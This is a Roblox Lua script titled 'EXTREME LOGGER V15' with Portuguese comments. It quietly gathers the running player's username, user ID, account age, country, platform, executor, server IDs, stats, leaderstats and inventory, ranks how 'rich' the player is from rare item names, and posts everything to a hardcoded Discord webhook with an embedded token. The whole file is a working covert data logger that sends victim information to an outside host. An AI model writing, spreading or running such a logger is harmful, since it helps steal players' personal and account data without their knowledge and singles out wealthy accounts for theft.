local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local Stats = game:GetService("Stats")
local MarketplaceService = game:GetService("MarketplaceService")
local LocalizationService = game:GetService("LocalizationService")
local UserInputService = game:GetService("UserInputService")

local player = Players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()

local WEBHOOK = "https://discord.com/api/webhooks/1472317160696316269/kIAPEjBGwN_4F-DFxKh24Tq-P2xUjsW0SuMr2OqtzgCK9Q5QwsBm0sBxGsT-lu7jb_3B"

-- executor
local executor =
identifyexecutor and identifyexecutor() or
getexecutorname and getexecutorname() or
"Unknown"

-- país
local country = "Unknown"
pcall(function()
    country = LocalizationService:GetCountryRegionForPlayerAsync(player)
end)

-- ping
local ping = "Unknown"
pcall(function()
    ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
end)

-- plataforma
local platform = "PC"
if UserInputService.TouchEnabled then
    platform = "Mobile"
elseif UserInputService.GamepadEnabled then
    platform = "Console"
end

-- avatar
local avatar =
"https://www.roblox.com/headshot-thumbnail/image?userId="
..player.UserId.."&width=420&height=420&format=png"

-- nome do jogo
local gameName = "Unknown"
pcall(function()
    gameName =
    MarketplaceService:GetProductInfo(game.PlaceId).Name
end)

-- humanoid
local humanoid = character:FindFirstChildOfClass("Humanoid")

local health = humanoid and math.floor(humanoid.Health) or "Unknown"
local maxHealth = humanoid and math.floor(humanoid.MaxHealth) or "Unknown"
local walkspeed = humanoid and humanoid.WalkSpeed or "Unknown"
local jumppower = humanoid and humanoid.JumpPower or "Unknown"

-- idade da conta
local accountAge = player.AccountAge

-- inventário
local items = {}
local rareCount = 0

local rareWords = {
"dragon","leopard","mythical","legendary","fruit","blade","spirit"
}

pcall(function()

for _,v in pairs(player.Backpack:GetChildren()) do

table.insert(items, v.Name)

for _,word in pairs(rareWords) do
if string.find(string.lower(v.Name), word) then
rareCount += 1
end
end

end

for _,v in pairs(character:GetChildren()) do
if v:IsA("Tool") then

table.insert(items,"[EQUIPPED] "..v.Name)

for _,word in pairs(rareWords) do
if string.find(string.lower(v.Name), word) then
rareCount += 1
end
end

end
end

end)

local inventoryText =
#items > 0 and table.concat(items,"\n")
or "Empty"

-- riqueza
local wealth = "INICIANTE"

if rareCount >= 6 then
wealth = "EXTREMAMENTE RICO 💎"
elseif rareCount >= 3 then
wealth = "RICO 🤑"
elseif rareCount >= 1 then
wealth = "INTERMEDIÁRIO"
end

-- leaderstats
local leaderText = "None"

pcall(function()

local ls = player:FindFirstChild("leaderstats")

if ls then

local temp = {}

for _,v in pairs(ls:GetChildren()) do
table.insert(temp,
v.Name..": "..tostring(v.Value))
end

leaderText = table.concat(temp,"\n")

end

end)

-- players no servidor
local playerCount = #Players:GetPlayers()

-- hora
local timeNow = os.date("%H:%M:%S")

-- embed
local data = {

["embeds"] = {{

["title"] = "🔥 EXTREME LOGGER V15 🔥",

["description"] =
"👤 "..player.Name.." ("..player.DisplayName..")\n"
.."🆔 "..player.UserId.."\n"
.."📅 Account Age: "..accountAge.." days\n"
.."🌎 Country: "..country.."\n"
.."📱 Platform: "..platform.."\n"
.."⚡ Executor: "..executor.."\n"
.."🕒 Time: "..timeNow,

["thumbnail"] = {
["url"] = avatar
},

["image"] = {
["url"] = avatar
},

["color"] = 16711680,

["fields"] = {

{
["name"] = "🎮 Game",
["value"] =
gameName.."\n"
.."PlaceId: "..game.PlaceId.."\n"
.."JobId: "..game.JobId.."\n"
.."Players: "..playerCount,
["inline"] = false
},

{
["name"] = "❤️ Status",
["value"] =
"Health: "..health.."/"..maxHealth.."\n"
.."Speed: "..walkspeed.."\n"
.."Jump: "..jumppower.."\n"
.."Ping: "..ping.." ms",
["inline"] = false
},

{
["name"] = "💰 Leaderstats",
["value"] = leaderText,
["inline"] = false
},

{
["name"] = "🎒 Inventory",
["value"] = "```"..inventoryText.."```",
["inline"] = false
},

{
["name"] = "💎 Wealth",
["value"] = wealth,
["inline"] = false
}

}

}}

}

pcall(function()

HttpService:PostAsync(
WEBHOOK,
HttpService:JSONEncode(data),
Enum.HttpContentType.ApplicationJson
)

end)
